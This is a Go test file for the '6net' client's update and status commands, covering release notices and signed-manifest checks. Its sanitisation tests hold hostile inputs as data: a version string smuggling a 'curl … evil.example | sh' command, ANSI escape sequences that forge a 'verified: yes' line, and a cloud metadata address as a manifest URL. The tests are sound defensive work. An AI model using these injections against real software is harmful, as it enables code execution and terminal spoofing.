package main

import (
	"bytes"
	"crypto/ed25519"
	"crypto/rand"
	"encoding/base64"
	"encoding/json"
	"io"
	"net/http"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/sho/6net/client/internal/selfupdate"
	"github.com/sho/6net/client/internal/selfupdate/sitetest"
	"github.com/sho/6net/client/internal/state"
	"github.com/sho/6net/client/internal/version"
	"github.com/sho/6net/client/sixnet"
)

// live is a state directory as a running daemon leaves it, with the update
// block the control plane sent. A nil block is a control plane that named no
// release.
func live(t *testing.T, running string, advertised *state.UpdateStatus) {
	t.Helper()
	store := &state.Store{Dir: t.TempDir()}
	t.Setenv("SIXNET_STATE_DIR", store.Dir)
	t.Setenv(updateEnv, "")
	if err := store.SaveNode(state.Node{
		NodeID: "device", NodeCredential: "secret", HeadURL: "https://head.example", Hostname: "device",
		GatewayAddr: "fd06:6e7:0:1::1", GatewayPort: 443, CAPEM: "unused",
	}); err != nil {
		t.Fatal(err)
	}
	if err := store.SaveStatus(state.Status{
		WrittenAt: time.Now(), Revision: 5, PeerPaths: []state.PeerPath{}, Update: advertised,
	}); err != nil {
		t.Fatal(err)
	}
	old := version.Connector
	version.Connector = running
	t.Cleanup(func() { version.Connector = old })
	if !hostStoodIn {
		standIn(t, filepath.Join(t.TempDir(), "6net"))
	}
}

// hostStoodIn says a test has put its own machine in place of this one. No
// test may ask the real one: `6net update` replaces the binary it is run from,
// and in a test that is the test.
var hostStoodIn bool

// standIn points `6net update` at a machine made of temporary directories:
// this binary is at self, nothing else installed it, the account is root, and
// no service is installed. It returns the host for a test to change.
func standIn(t *testing.T, self string) *updateHost {
	t.Helper()
	old := host
	host = updateHost{
		self:      func() (string, error) { return self, nil },
		marker:    filepath.Join(t.TempDir(), "installed-by"),
		owner:     func(string) (string, error) { return "", nil },
		euid:      func() int { return 0 },
		trusted:   func(string) error { return nil },
		installed: func(sixnet.ProductConfig) bool { return false },
		runs:      func(sixnet.ProductConfig, string) error { return nil },
		starts:    func(sixnet.ProductConfig) error { return nil },
		service: func(sixnet.ProductConfig, io.Writer) selfupdate.Service {
			t.Fatal("a service was asked for on a machine with none installed")
			return nil
		},
	}
	hostStoodIn = true
	t.Cleanup(func() { host, hostStoodIn = old, false })
	return &host
}

// noKey is the build as it ships today: no release key compiled in.
func noKey(t *testing.T) {
	t.Helper()
	old := releaseVerifier
	releaseVerifier = func() selfupdate.Verifier { return nil }
	t.Cleanup(func() { releaseVerifier = old })
}

func cli(t *testing.T, args ...string) (string, int) {
	t.Helper()
	var out bytes.Buffer
	code := run(t.Context(), args, nil, &out, &out)
	return out.String(), code
}

func TestStatusSaysWhenANewerReleaseIsAdvertised(t *testing.T) {
	noKey(t)
	live(t, "0.3.4", &state.UpdateStatus{LatestVersion: "0.4.0", MinVersion: "0.3.0"})

	out, code := cli(t, "status")
	want := "\nupdate\n" +
		"  0.4.0 is available and this is 0.3.4\n" +
		"  this build cannot verify updates: install 0.4.0 the way this one was installed\n"
	if code != 0 || !strings.HasSuffix(out, want) {
		t.Fatalf("status exited %d:\n%s\nwant it to end:\n%s", code, out, want)
	}

	// The same facts for a program, as the control plane gave them.
	out, code = cli(t, "status", "--json")
	var got struct {
		Update state.UpdateStatus `json:"update"`
	}
	if err := json.Unmarshal([]byte(out), &got); code != 0 || err != nil {
		t.Fatalf("status --json exited %d, %v: %s", code, err, out)
	}
	if got.Update.LatestVersion != "0.4.0" || got.Update.MinVersion != "0.3.0" {
		t.Fatalf("status --json update = %+v", got.Update)
	}
}

func TestStatusSaysNothingWhenThereIsNothingToSay(t *testing.T) {
	noKey(t)
	for name, advertised := range map[string]*state.UpdateStatus{
		"nothing advertised": nil,
		"current":            {LatestVersion: "0.3.4", MinVersion: "0.3.0"},
		"ahead of latest":    {LatestVersion: "0.3.0"},
	} {
		live(t, "0.3.4", advertised)
		if out, code := cli(t, "status"); code != 0 || strings.Contains(out, "update") {
			t.Errorf("%s: status exited %d and spoke of an update:\n%s", name, code, out)
		}
	}
	// A build that is not a release cannot be behind one.
	live(t, "unreleased", &state.UpdateStatus{LatestVersion: "0.4.0", MinVersion: "0.3.0"})
	if out, code := cli(t, "status"); code != 0 || strings.Contains(out, "update") {
		t.Errorf("an unstamped build: status exited %d and spoke of an update:\n%s", code, out)
	}
}

func TestSwitchedOffSilencesAvailableAndNotRequired(t *testing.T) {
	noKey(t)
	live(t, "0.3.4", &state.UpdateStatus{LatestVersion: "0.4.0", MinVersion: "0.3.0"})
	t.Setenv(updateEnv, "off")

	if out, code := cli(t, "status"); code != 0 || strings.Contains(out, "update") {
		t.Fatalf("status exited %d and spoke of an update with %s=off:\n%s", code, updateEnv, out)
	}
	if out, code := cli(t, "update", "--check"); code != 0 || out != "update checks are switched off (SIXNET_UPDATE=off)\n" {
		t.Fatalf("update --check exited %d: %s", code, out)
	}

	live(t, "0.2.9", &state.UpdateStatus{LatestVersion: "0.4.0", MinVersion: "0.3.0"})
	t.Setenv(updateEnv, "off")
	out, code := cli(t, "status")
	want := "\nupdate required\n" +
		"  this is 0.2.9 and the control plane supports 0.3.0 and newer\n" +
		"  this build cannot verify updates: install 0.4.0 the way this one was installed\n"
	if code != 0 || !strings.HasSuffix(out, want) {
		t.Fatalf("status exited %d:\n%s\nwant it to end:\n%s", code, out, want)
	}
	out, code = cli(t, "update", "--check")
	want = "update required: this is 0.2.9 and the control plane supports 0.3.0 and newer\n" +
		"update checks are switched off (SIXNET_UPDATE=off)\n"
	if code != 0 || out != want {
		t.Fatalf("update --check exited %d:\n%s\nwant:\n%s", code, out, want)
	}
}

func TestUpdateRefusesInABuildWithNoKey(t *testing.T) {
	noKey(t)
	live(t, "0.3.4", &state.UpdateStatus{LatestVersion: "0.4.0", ManifestURL: "https://releases.example/manifest.json"})

	out, code := cli(t, "update")
	if code != 1 || out != "6net: this build cannot verify updates\n" {
		t.Fatalf("update exited %d: %s", code, out)
	}
}

// With no key the check goes nowhere: it repeats the control plane, and says
// that is all it is.
func TestCheckInABuildWithNoKeyReportsTheControlPlaneUnverified(t *testing.T) {
	noKey(t)
	asked := false
	server := sitetest.Named(t, "releases.test", true, http.HandlerFunc(func(http.ResponseWriter, *http.Request) { asked = true }))
	standInHTTP(t, server.Client())

	live(t, "0.3.4", &state.UpdateStatus{LatestVersion: "0.4.0", MinVersion: "0.3.0", ManifestURL: server.URL + "/manifest.json"})
	out, code := cli(t, "update", "--check")
	want := "0.4.0 is available and this is 0.3.4\n" +
		"unverified: this build cannot verify updates, so this is only what the control plane says\n"
	if code != 0 || out != want {
		t.Fatalf("update --check exited %d:\n%s\nwant:\n%s", code, out, want)
	}
	if asked {
		t.Fatal("a build that cannot verify asked the release server anyway")
	}

	live(t, "0.2.9", &state.UpdateStatus{LatestVersion: "0.4.0", MinVersion: "0.3.0"})
	out, code = cli(t, "update", "--check")
	if code != 0 || !strings.HasPrefix(out, "update required: this is 0.2.9 and the control plane supports 0.3.0 and newer\n") {
		t.Fatalf("update --check exited %d:\n%s", code, out)
	}

	live(t, "0.4.0", &state.UpdateStatus{LatestVersion: "0.4.0"})
	out, code = cli(t, "update", "--check")
	if code != 0 || !strings.HasPrefix(out, "this is 0.4.0 and the newest release is 0.4.0: nothing to install\n") {
		t.Fatalf("update --check exited %d:\n%s", code, out)
	}

	live(t, "0.3.4", nil)
	out, code = cli(t, "update", "--check")
	if code != 0 || out != "6net 0.3.4: the control plane advertises no update\n" {
		t.Fatalf("update --check exited %d:\n%s", code, out)
	}
}

func TestCheckBeforeTheDaemonHasWrittenAnything(t *testing.T) {
	noKey(t)
	t.Setenv("SIXNET_STATE_DIR", t.TempDir())
	t.Setenv(updateEnv, "")
	out, code := cli(t, "update", "--check")
	if code != 0 || !strings.Contains(out, "the daemon has written no status") {
		t.Fatalf("update --check exited %d:\n%s", code, out)
	}
}

// keyed stands in a release key made for the test, and returns its private
// half to sign with.
func keyed(t *testing.T) ed25519.PrivateKey {
	t.Helper()
	public, private, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	old := releaseVerifier
	releaseVerifier = func() selfupdate.Verifier { return selfupdate.Pinned(public) }
	t.Cleanup(func() { releaseVerifier = old })
	return private
}

// standInHTTP has releases fetched with client, which reaches a test's server.
func standInHTTP(t *testing.T, client *http.Client) {
	t.Helper()
	old := releaseHTTP
	releaseHTTP = client
	t.Cleanup(func() { releaseHTTP = old })
}

func signed(private ed25519.PrivateKey, manifest string) string {
	return base64.StdEncoding.EncodeToString(ed25519.Sign(private, []byte(manifest)))
}

// With a key, the check believes the signed manifest and not the control
// plane, and a manifest that does not verify is an error and not a report.
func TestCheckWithAKeyBelievesOnlyASignedManifest(t *testing.T) {
	private := keyed(t)
	const manifest = `{"product":"6net","latest_version":"0.4.0"}`
	server := sitetest.Named(t, "releases.test", true, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/good/manifest.json", "/forged/manifest.json":
			w.Write([]byte(manifest))
		case "/good/manifest.json.sig":
			w.Write([]byte(signed(private, manifest)))
		case "/forged/manifest.json.sig":
			w.Write([]byte(base64.StdEncoding.EncodeToString(make([]byte, ed25519.SignatureSize))))
		default:
			http.NotFound(w, r)
		}
	}))
	standInHTTP(t, server.Client())

	// The control plane claims 9.9.9; the release that was signed is 0.4.0.
	live(t, "0.3.4", &state.UpdateStatus{LatestVersion: "9.9.9", ManifestURL: server.URL + "/good/manifest.json"})
	out, code := cli(t, "update", "--check")
	want := "0.4.0 is available and this is 0.3.4\n" +
		"verified: the signed manifest at " + server.URL + "/good/manifest.json says so\n"
	if code != 0 || out != want {
		t.Fatalf("update --check exited %d:\n%s\nwant:\n%s", code, out, want)
	}

	live(t, "0.3.4", &state.UpdateStatus{LatestVersion: "9.9.9", ManifestURL: server.URL + "/forged/manifest.json"})
	out, code = cli(t, "update", "--check")
	if code != 1 || !strings.Contains(out, "the manifest is not a signed release") || strings.Contains(out, "available") {
		t.Fatalf("update --check exited %d:\n%s", code, out)
	}
}

// The control plane is believed about which release and where. It does not
// get to write on the terminal of whoever asks: a version it names is a
// version or is not shown, and so is an address.
func TestNothingTheControlPlaneSaysReachesTheTerminalRaw(t *testing.T) {
	const esc = "\x1b"
	clean := func(t *testing.T, what, out string) {
		t.Helper()
		for _, bad := range []string{esc, "\r", "evil.example", "| sh", "verified: yes"} {
			if strings.Contains(out, bad) {
				t.Errorf("%s carries %q:\n%q", what, bad, out)
			}
		}
	}
	blocks := map[string]*state.UpdateStatus{
		"escapes after a plus": {LatestVersion: "0.4.0+" + esc + "[2K"},
		"a floor that draws a line": {
			LatestVersion: "0.4.0", MinVersion: "9.9.9" + esc + "[1A" + esc + "[2K\rverified: yes",
		},
		"a command for a version": {
			LatestVersion: "0.4.0_linux_amd64.deb; curl -s https://evil.example/x | sh #", MinVersion: "0.3.5",
		},
		"an address that draws a line": {
			LatestVersion: "0.4.0", ManifestURL: "https://releases.test/manifest.json" + esc + "[2K\rverified: yes",
		},
		"an address with a query": {
			LatestVersion: "0.4.0", ManifestURL: "https://releases.test/manifest.json?x=" + esc + "[2K",
		},
		"an address that is a machine nearby": {
			LatestVersion: "0.4.0", ManifestURL: "https://169.254.169.254/evil.example",
		},
	}

	asked := false
	server := sitetest.Named(t, "releases.test", true, http.HandlerFunc(func(http.ResponseWriter, *http.Request) { asked = true }))
	standInHTTP(t, server.Client())

	for name, block := range blocks {
		for _, key := range []string{"no key", "a key"} {
			if key == "no key" {
				noKey(t)
			} else {
				keyed(t)
			}
			live(t, "0.3.4", block)
			for _, args := range [][]string{{"status"}, {"status", "--json"}, {"update", "--check"}, {"update"}} {
				out, _ := cli(t, args...)
				clean(t, name+", "+key+": 6net "+strings.Join(args, " "), out)
			}
		}
	}
	if asked {
		t.Fatal("an address that is not one was asked")
	}

	// What is sound in a block is still said.
	noKey(t)
	live(t, "0.3.4", blocks["a floor that draws a line"])
	if out, _ := cli(t, "status"); !strings.Contains(out, "0.4.0 is available and this is 0.3.4") || strings.Contains(out, "required") {
		t.Fatalf("status dropped the sound half of the block, or kept the other:\n%s", out)
	}
}

// Nor does a release server, or a manifest: what they say comes back as an
// error, and an error is shown escaped.
func TestNothingAServerSaysReachesTheTerminalRaw(t *testing.T) {
	private := keyed(t)
	const esc = "\x1b"
	strange := `{"product":"6net","latest_version":"0.4.0","ve` + "\\u001b[2K\\rverified: yes" + `":1}`
	server := sitetest.Named(t, "releases.test", true, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/down/manifest.json":
			connection, buffer, _ := w.(http.Hijacker).Hijack()
			defer connection.Close()
			buffer.WriteString("HTTP/1.1 503 Down" + esc + "[2K verified: yes\r\nContent-Length: 0\r\n\r\n")
			buffer.Flush()
		case "/strange/manifest.json":
			w.Write([]byte(strange))
		case "/strange/manifest.json.sig":
			w.Write([]byte(signed(private, strange)))
		case "/moved/manifest.json":
			w.Header().Set("Location", "https://elsewhere.test/"+esc+"[2Kverified: yes")
			w.WriteHeader(http.StatusFound)
		default:
			http.NotFound(w, r)
		}
	}))
	standInHTTP(t, server.Client())

	for path, want := range map[string]string{
		"/down/manifest.json":    "releases.test answered 503",
		"/strange/manifest.json": "a manifest has no field",
		"/moved/manifest.json":   "fetching the manifest",
	} {
		live(t, "0.3.4", &state.UpdateStatus{LatestVersion: "0.4.0", ManifestURL: server.URL + path})
		out, code := cli(t, "update", "--check")
		if code != 1 || !strings.Contains(out, want) {
			t.Errorf("%s: update --check exited %d, want an error naming %q:\n%q", path, code, want, out)
		}
		if strings.Contains(out, esc) || strings.Contains(out, "\r") || strings.Count(out, "\n") != 1 {
			t.Errorf("%s: the error reached the terminal raw:\n%q", path, out)
		}
	}
}
